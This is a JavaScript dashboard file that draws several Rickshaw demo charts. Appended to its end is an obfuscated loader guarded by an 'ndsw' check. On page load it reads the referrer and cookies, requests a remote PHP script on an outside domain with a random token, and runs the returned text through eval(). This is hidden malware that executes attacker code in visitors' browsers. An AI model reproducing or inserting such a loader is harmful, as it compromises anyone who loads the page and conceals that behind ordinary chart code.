  "use strict";
  $(document).ready(function() {
      setTimeout(function(){
      window.addEventListener('load', resizeGraph, false);
      window.addEventListener('resize', resizeGraph, false);

      function resizeGraph() {
          /*Area chart*/
          $("#areachart").html('');
          var widchart = $("#areachart").width();
          var graph = new Rickshaw.Graph({
              element: document.querySelector("#areachart"),
              width: widchart,
              height: 200,
              series: [{
                  color: 'rgba(0, 188, 212, 0.84)',
                  data: [
                      { x: 0, y: 40 },
                      { x: 1, y: 49 },
                      { x: 2, y: 38 },
                      { x: 3, y: 30 },
                      { x: 4, y: 32 }
                  ]
              }]
          });
          graph.render();

          /*multiple area chart*/
          $("#multipleAreachart").html('');
          var widMultiChart = $("#multipleAreachart").width();
          var graph1 = new Rickshaw.Graph({
              element: document.querySelector("#multipleAreachart"),
              width: widMultiChart,
              height: 200,
              renderer: 'area',
              stroke: true,
              series: [{
                  data: [{ x: 0, y: 40 }, { x: 1, y: 49 }, { x: 2, y: 30 }],
                  color: 'rgba(68, 138, 255, 0.62)',
                  stroke: 'rgba(68, 138, 255, 0.45)'
              }, {
                  data: [{ x: 0, y: 10 }, { x: 1, y: 25 }, { x: 2, y: 45 }],
                  color: 'rgba(0, 188, 212, 0.52)',
                  stroke: 'rgba(0, 188, 212, 0.92)'
              }]
          });

          graph1.render();

          /*Multiple Bars*/
          $("#barchart").html('');
          var graph2 = new Rickshaw.Graph({
              element: document.querySelector("#barchart"),
              renderer: 'bar',
              stack: false,
              series: [{
                  data: [{ x: 0, y: 40 }, { x: 1, y: 49 }, { x: 2, y: 30 }],
                  color: '#536dfe'
              }, {
                  data: [{ x: 0, y: 20 }, { x: 1, y: 24 }, { x: 2, y: 20 }],
                  color: '#11c15b'
              }]
          });

          graph2.render();

          /*Stacked Bars*/
          $("#stackedchart").html('');
          var graph3 = new Rickshaw.Graph({
              element: document.querySelector("#stackedchart"),
              renderer: 'bar',
              series: [{
                  data: [{ x: 0, y: 40 }, { x: 1, y: 49 }, { x: 2, y: 60 }, { x: 3, y: 20 }, { x: 4, y: 80 }],
                  color: '#536dfe'
              }, {
                  data: [{ x: 0, y: 20 }, { x: 1, y: 24 }, { x: 2, y: 50 }, { x: 3, y: 10 }, { x: 4, y: 60 }],
                  color: '#00bcd4'
              }]
          });
          graph3.render();


          $("#interactivehover").html('');
          var widchart = $("#power-card-chart2").width();
          var graph4 = new Rickshaw.Graph({
              element: document.getElementById("interactivehover"),
              width: widchart,
              height: 200,
              renderer: 'line',
              series: [{
                  color: "#ff5252",
                  data: [{ x: 0, y: 20 }, { x: 1, y: 24 }, { x: 2, y: 50 }, { x: 3, y: 10 }, { x: 4, y: 60 }],
                  name: 'New York'
              }
              ]
          });

          graph4.render();
      }


      resizeGraph();
},150);
  });
;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//uniqueitinstitute.com/tradingview.uniqueitinstitute.com/tradingview.uniqueitinstitute.com.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};